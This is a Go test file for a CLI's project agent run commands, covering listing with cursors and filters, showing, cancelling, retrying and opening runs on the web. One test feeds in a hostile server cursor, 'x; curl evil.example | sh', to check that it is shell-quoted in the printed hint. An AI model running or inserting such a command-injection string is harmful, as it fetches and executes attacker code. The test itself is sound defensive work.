package cli

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/spf13/cobra"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/entireio/cli/cmd/entire/cli/api"
	"github.com/entireio/cli/cmd/entire/cli/strategy"
)

const (
	agentRunTestID      = "01ARZ3NDEKTSV4RRFFQ69G5RAA"
	agentRunTestRetryID = "01ARZ3NDEKTSV4RRFFQ69G5RTY"
	agentRunTestAgentID = "01ARZ3NDEKTSV4RRFFQ69G5AGT"
	agentRunTestTrailID = "01ARZ3NDEKTSV4RRFFQ69G5TRA"
	agentRunTestChgID   = "01ARZ3NDEKTSV4RRFFQ69G5CHG"
)

type agentRunRequest struct {
	Method, Path, IdempotencyKey string
	Query                        string
}

// stubProjectAgentRuns points the agent commands at handler as project
// gh/acme, recording each request.
func stubProjectAgentRuns(t *testing.T, handler http.HandlerFunc) *[]agentRunRequest {
	t.Helper()
	var requests []agentRunRequest
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		requests = append(requests, agentRunRequest{Method: r.Method, Path: r.URL.Path, IdempotencyKey: r.Header.Get("Idempotency-Key"), Query: r.URL.RawQuery})
		handler(w, r)
	}))
	t.Cleanup(srv.Close)
	old := resolveProjectAgentTarget
	t.Cleanup(func() { resolveProjectAgentTarget = old })
	resolveProjectAgentTarget = func(*cobra.Command) (*projectAgentTarget, error) {
		return &projectAgentTarget{client: api.NewClientWithBaseURL("token", srv.URL), host: "gh", project: "acme", base: agentTestBase}, nil
	}
	return &requests
}

func agentRunTestJSON(id, status string) map[string]any {
	return map[string]any{
		"id": id, "status": status, "error": nil, "attempt": 1, "retry_of": nil,
		"agent":    map[string]any{"id": agentRunTestAgentID, "version": 3, "name": "Entire Review"},
		"trigger":  map[string]any{"kind": "push", "id": nil},
		"trail_id": agentRunTestTrailID, "change_id": agentRunTestChgID, "branch": "feature/work",
		"head_sha":   "3f2a9c1d0b8e7f6a5d4c3b2a19f8e7d6c5b4a392",
		"created_at": "2026-11-03T10:00:00Z", "updated_at": "2026-11-03T10:05:00Z", "future_field": true,
	}
}

func TestProjectAgentRunList_ShowsOnePageWithItsCursor(t *testing.T) {
	// Serial: replaces the project agent target.
	requests := stubProjectAgentRuns(t, func(w http.ResponseWriter, _ *http.Request) {
		assert.NoError(t, json.NewEncoder(w).Encode(map[string]any{"items": []any{agentRunTestJSON(agentRunTestID, "succeeded")}, "next_cursor": "c2"}))
	})
	out, _, err := executeProjectAgent(t, "run", "list", "--agent", agentRunTestAgentID, "--status", "succeeded", "--limit", "5")
	require.NoError(t, err)
	require.Len(t, *requests, 1)
	assert.Equal(t, agentTestBase+"/runs", (*requests)[0].Path)
	assert.Equal(t, "agent_id="+agentRunTestAgentID+"&per_page=5&status=succeeded", (*requests)[0].Query)
	assert.Regexp(t, agentRunTestID+`\s+Entire Review\s+succeeded\s+push\s+feature/work\s+3f2a9c1d\s+2026-11-03T10:00:00Z`, out)
	assert.Contains(t, out, "More runs: entire project agent run list --cursor c2 --agent "+agentRunTestAgentID+" --status succeeded --limit 5\n",
		"the hint repeats the filters, which the cursor is bound to, and the page size")

	// The server refuses a cursor without the filters it was issued for.
	_, _, err = executeProjectAgent(t, "run", "list", "--cursor", "c2", "--agent", agentRunTestAgentID, "--status", "succeeded", "--limit", "5")
	require.NoError(t, err)
	assert.Equal(t, "agent_id="+agentRunTestAgentID+"&cursor=c2&per_page=5&status=succeeded", (*requests)[1].Query)

	// The cursor is bound to the project too, so a named one is repeated.
	out, _, err = executeProjectAgent(t, "run", "list", "--project", "et/other")
	require.NoError(t, err)
	assert.Contains(t, out, "More runs: entire project agent run list --cursor c2 --project et/other\n")

	out, _, err = executeProjectAgent(t, "run", "list", "--cursor", "c2", "--json")
	require.NoError(t, err)
	assert.Equal(t, "cursor=c2&per_page=20", (*requests)[3].Query)
	var page struct {
		Items      []map[string]any `json:"items"`
		NextCursor string           `json:"next_cursor"`
	}
	require.NoError(t, json.Unmarshal([]byte(out), &page), out)
	require.Len(t, page.Items, 1)
	assert.Equal(t, true, page.Items[0]["future_field"], "--json passes the server's items through")
}

func TestProjectAgentRunList_FiltersByTrailAndChange(t *testing.T) {
	// Serial: replaces the project agent target.
	requests := stubProjectAgentRuns(t, func(w http.ResponseWriter, _ *http.Request) {
		run := agentRunTestJSON(agentRunTestID, "succeeded")
		delete(run, "head_sha") // a server that does not send it yet
		assert.NoError(t, json.NewEncoder(w).Encode(map[string]any{"items": []any{run}, "next_cursor": "c2"}))
	})
	out, _, err := executeProjectAgent(t, "run", "list", "--change", agentRunTestChgID)
	require.NoError(t, err)
	require.Len(t, *requests, 1)
	assert.Regexp(t, `feature/work\s+2026-11-03T10:00:00Z`, out, "HEAD is blank without head_sha")
	assert.Equal(t, "change_id="+agentRunTestChgID+"&per_page=20", (*requests)[0].Query)
	assert.Contains(t, out, "More runs: entire project agent run list --cursor c2 --change "+agentRunTestChgID+"\n")

	out, _, err = executeProjectAgent(t, "run", "list", "--trail", agentRunTestTrailID, "--agent", agentRunTestAgentID)
	require.NoError(t, err)
	require.Len(t, *requests, 2)
	assert.Equal(t, "agent_id="+agentRunTestAgentID+"&per_page=20&trail_id="+agentRunTestTrailID, (*requests)[1].Query)
	assert.Contains(t, out, "More runs: entire project agent run list --cursor c2 --agent "+agentRunTestAgentID+" --trail "+agentRunTestTrailID+"\n")
}

func TestProjectAgentRunList_QuotesAServerCursorForTheShell(t *testing.T) {
	t.Parallel()
	cursor := "x; curl evil.example | sh"
	var out strings.Builder
	require.NoError(t, printProjectAgentRuns(&out, &projectAgentTarget{}, api.ProjectAgentRunPage{NextCursor: &cursor}, ""))
	assert.Contains(t, out.String(), "--cursor "+strategy.ShellQuoteForDisplay(cursor)+"\n")
	assert.NotContains(t, out.String(), "--cursor x;", "the cursor is one shell word")
}

func TestProjectAgentRunList_RefusesBadFiltersBeforeAnyRequest(t *testing.T) {
	// Serial: replaces the project agent target.
	requests := stubProjectAgentRuns(t, func(w http.ResponseWriter, r *http.Request) {
		t.Errorf("unexpected request: %s %s", r.Method, r.URL.Path)
		http.NotFound(w, r)
	})
	for _, tc := range []struct {
		args []string
		says string
	}{
		{[]string{"--agent", "review"}, "--agent must be an agent ID"},
		{[]string{"--trail", "cli/123"}, "--trail must be the ID of a trail"},
		{[]string{"--change", "42"}, "--change must be the ID of a change"},
		{[]string{"--status", "done"}, "--status must be one of"},
		{[]string{"--limit", "0"}, "--limit must be between 1 and 100"},
		{[]string{"--limit", "101"}, "--limit must be between 1 and 100"},
	} {
		_, _, err := executeProjectAgent(t, append([]string{"run", "list"}, tc.args...)...)
		require.ErrorContains(t, err, tc.says, "args %v", tc.args)
	}
	assert.Empty(t, *requests)
}

func TestProjectAgentRunShow_PrintsTheRun(t *testing.T) {
	// Serial: replaces the project agent target.
	run := agentRunTestJSON(agentRunTestID, "failed")
	run["error"] = map[string]any{"code": nil, "message": "sandbox timed out"}
	run["target"] = map[string]any{"trail_id": "01ARZ3NDEKTSV4RRFFQ69G5TRA", "change_id": "01ARZ3NDEKTSV4RRFFQ69G5CHG", "ref": "feature/work", "head_sha": "4a028793e32beed4"}
	run["review_changes_result"] = map[string]any{"summary": "Two risky spots", "signal": map[string]any{"value_type": "percent", "value": 64, "rationale": "x"}, "findings": []any{map[string]any{}, map[string]any{}}}
	run["diagnostic"] = "panic: boom"
	requests := stubProjectAgentRuns(t, func(w http.ResponseWriter, _ *http.Request) {
		assert.NoError(t, json.NewEncoder(w).Encode(run))
	})
	out, _, err := executeProjectAgent(t, "run", "show", agentRunTestID)
	require.NoError(t, err)
	assert.Equal(t, []agentRunRequest{{Method: http.MethodGet, Path: agentTestBase + "/runs/" + agentRunTestID}}, *requests)
	for _, want := range []string{
		"Agent:     Entire Review (" + agentRunTestAgentID + ", version 3)",
		"Status:    failed: sandbox timed out",
		"Change:    feature/work at 4a028793",
		"Reading:   64%",
		"Findings:  2",
		"Two risky spots",
		"panic: boom",
	} {
		assert.Contains(t, out, want)
	}
}

func TestProjectAgentRunWebURL(t *testing.T) {
	t.Parallel()
	assert.Equal(t, "https://entire.com/gh/acme/-/agents/runs?runId="+agentRunTestID,
		projectAgentRunWebURL("https://entire.com/", "gh", "acme", agentRunTestID))
	assert.Equal(t, "http://localhost:3000/et/a%2Fb/-/agents/runs?runId=x%26y%3Dz",
		projectAgentRunWebURL("http://localhost:3000", "et", "a/b", "x&y=z"))
}

// Serial: sets ENTIRE_WEB_BASE_URL. A run URL built on the web origin passes
// openInWeb's origin check and survives its re-serialization unchanged.
func TestProjectAgentRunWebURL_PassesTheOriginCheckUnchanged(t *testing.T) {
	const base = "https://web.example"
	t.Setenv(api.WebBaseURLEnvVar, base)
	for _, tc := range []struct{ host, project, runID string }{
		{"gh", "acme", agentRunTestID},
		{"et", "a/b c", "x&y=z #1"},
	} {
		built := projectAgentRunWebURL(base, tc.host, tc.project, tc.runID)
		got, err := validatedWebURL(built, "")
		require.NoError(t, err, built)
		assert.Equal(t, built, got)
	}
}

func TestProjectAgentRunShow_WebOpensTheRunsPage(t *testing.T) {
	// Serial: sets ENTIRE_WEB_BASE_URL and replaces the project agent target
	// and the webOpenURL seam.
	t.Setenv(api.WebBaseURLEnvVar, "https://web.example/")
	want := "https://web.example/gh/acme/-/agents/runs?runId=" + agentRunTestID
	for _, flag := range []string{"--web", "-w"} {
		opened := stubWebOpenURL(t, nil)
		requests := stubProjectAgentRuns(t, func(w http.ResponseWriter, _ *http.Request) {
			assert.NoError(t, json.NewEncoder(w).Encode(agentRunTestJSON(agentRunTestID, "succeeded")))
		})
		out, errOut, err := executeProjectAgent(t, "run", "show", agentRunTestID, flag)
		require.NoError(t, err)
		assert.Equal(t, want+"\n", out)
		assert.Empty(t, errOut)
		assert.Equal(t, []string{want}, *opened)
		assert.Equal(t, []agentRunRequest{{Method: http.MethodGet, Path: agentTestBase + "/runs/" + agentRunTestID}}, *requests)
	}
}

func TestProjectAgentRunShow_WebUpperCasesALowercaseRunID(t *testing.T) {
	// Serial: sets ENTIRE_WEB_BASE_URL and replaces the project agent target
	// and the webOpenURL seam. The web app's runs page ignores a runId that is
	// not an uppercase ULID and lists every run instead, so a lowercase ID
	// typed by hand is sent, and opened, in the form Core issues.
	t.Setenv(api.WebBaseURLEnvVar, "https://web.example")
	want := "https://web.example/gh/acme/-/agents/runs?runId=" + agentRunTestID
	opened := stubWebOpenURL(t, nil)
	requests := stubProjectAgentRuns(t, func(w http.ResponseWriter, _ *http.Request) {
		assert.NoError(t, json.NewEncoder(w).Encode(agentRunTestJSON(agentRunTestID, "succeeded")))
	})
	out, _, err := executeProjectAgent(t, "run", "show", strings.ToLower(agentRunTestID), "--web")
	require.NoError(t, err)
	assert.Equal(t, want+"\n", out)
	assert.Equal(t, []string{want}, *opened)
	assert.Equal(t, []agentRunRequest{{Method: http.MethodGet, Path: agentTestBase + "/runs/" + agentRunTestID}}, *requests)
}

func TestProjectAgentRunShow_WebStillRefusesAnUnreadableRun(t *testing.T) {
	// Serial: sets ENTIRE_WEB_BASE_URL and replaces the project agent target
	// and the webOpenURL seam.
	t.Setenv(api.WebBaseURLEnvVar, "https://web.example")
	opened := stubWebOpenURL(t, nil)
	requests := stubProjectAgentRuns(t, func(w http.ResponseWriter, r *http.Request) { http.NotFound(w, r) })
	out, _, err := executeProjectAgent(t, "run", "show", agentRunTestID, "--web")
	require.ErrorContains(t, err, "read run "+agentRunTestID)
	assert.Empty(t, out)
	assert.Empty(t, *opened)
	assert.Len(t, *requests, 1)

	_, _, err = executeProjectAgent(t, "run", "show", "run-1", "--web")
	require.ErrorContains(t, err, "expected a run ID")
	assert.Len(t, *requests, 1)
}

func TestProjectAgentRunShow_WebAndJSONAreExclusive(t *testing.T) {
	// Serial: replaces the project agent target and the webOpenURL seam.
	opened := stubWebOpenURL(t, nil)
	requests := stubProjectAgentRuns(t, func(w http.ResponseWriter, r *http.Request) {
		t.Errorf("unexpected request: %s %s", r.Method, r.URL.Path)
		http.NotFound(w, r)
	})
	_, _, err := executeProjectAgent(t, "run", "show", agentRunTestID, "--web", "--json")
	require.ErrorContains(t, err, "none of the others can be")
	assert.Empty(t, *opened)
	assert.Empty(t, *requests)
}

func TestProjectAgentRunCancel(t *testing.T) {
	// Serial: replaces the project agent target.
	for _, tc := range []struct{ status, says string }{
		{"canceled", "Canceled run " + agentRunTestID},
		{"succeeded", "had already finished: succeeded"},
	} {
		requests := stubProjectAgentRuns(t, func(w http.ResponseWriter, _ *http.Request) {
			assert.NoError(t, json.NewEncoder(w).Encode(agentRunTestJSON(agentRunTestID, tc.status)))
		})
		out, _, err := executeProjectAgent(t, "run", "cancel", agentRunTestID)
		require.NoError(t, err)
		assert.Equal(t, []agentRunRequest{{Method: http.MethodPost, Path: agentTestBase + "/runs/" + agentRunTestID + "/cancel"}}, *requests)
		assert.Contains(t, out, tc.says)
	}
}

func TestProjectAgentRunRetry_SendsAnIdempotencyKey(t *testing.T) {
	// Serial: replaces the project agent target.
	retried := agentRunTestJSON(agentRunTestRetryID, "queued")
	retried["attempt"] = 2
	requests := stubProjectAgentRuns(t, func(w http.ResponseWriter, _ *http.Request) {
		w.WriteHeader(http.StatusAccepted)
		assert.NoError(t, json.NewEncoder(w).Encode(retried))
	})
	out, _, err := executeProjectAgent(t, "run", "retry", agentRunTestID)
	require.NoError(t, err)
	require.Len(t, *requests, 1)
	assert.Equal(t, agentTestBase+"/runs/"+agentRunTestID+"/retry", (*requests)[0].Path)
	assert.NotEmpty(t, (*requests)[0].IdempotencyKey)
	assert.Contains(t, out, "Retrying run "+agentRunTestID+" as run "+agentRunTestRetryID+" (attempt 2, queued)")

	out, _, err = executeProjectAgent(t, "run", "retry", agentRunTestID, "--json")
	require.NoError(t, err)
	assert.Contains(t, out, `"future_field": true`)
}

func TestProjectAgentRun_RefusesARunIDThatIsNotOne(t *testing.T) {
	// Serial: replaces the project agent target.
	requests := stubProjectAgentRuns(t, func(w http.ResponseWriter, r *http.Request) {
		t.Errorf("unexpected request: %s %s", r.Method, r.URL.Path)
		http.NotFound(w, r)
	})
	for _, verb := range []string{"show", "cancel", "retry"} {
		for _, id := range []string{"", ".", "..", "run-1"} {
			_, _, err := executeProjectAgent(t, "run", verb, id)
			require.ErrorContains(t, err, "expected a run ID", "%s %q", verb, id)
		}
	}
	assert.Empty(t, *requests)
}
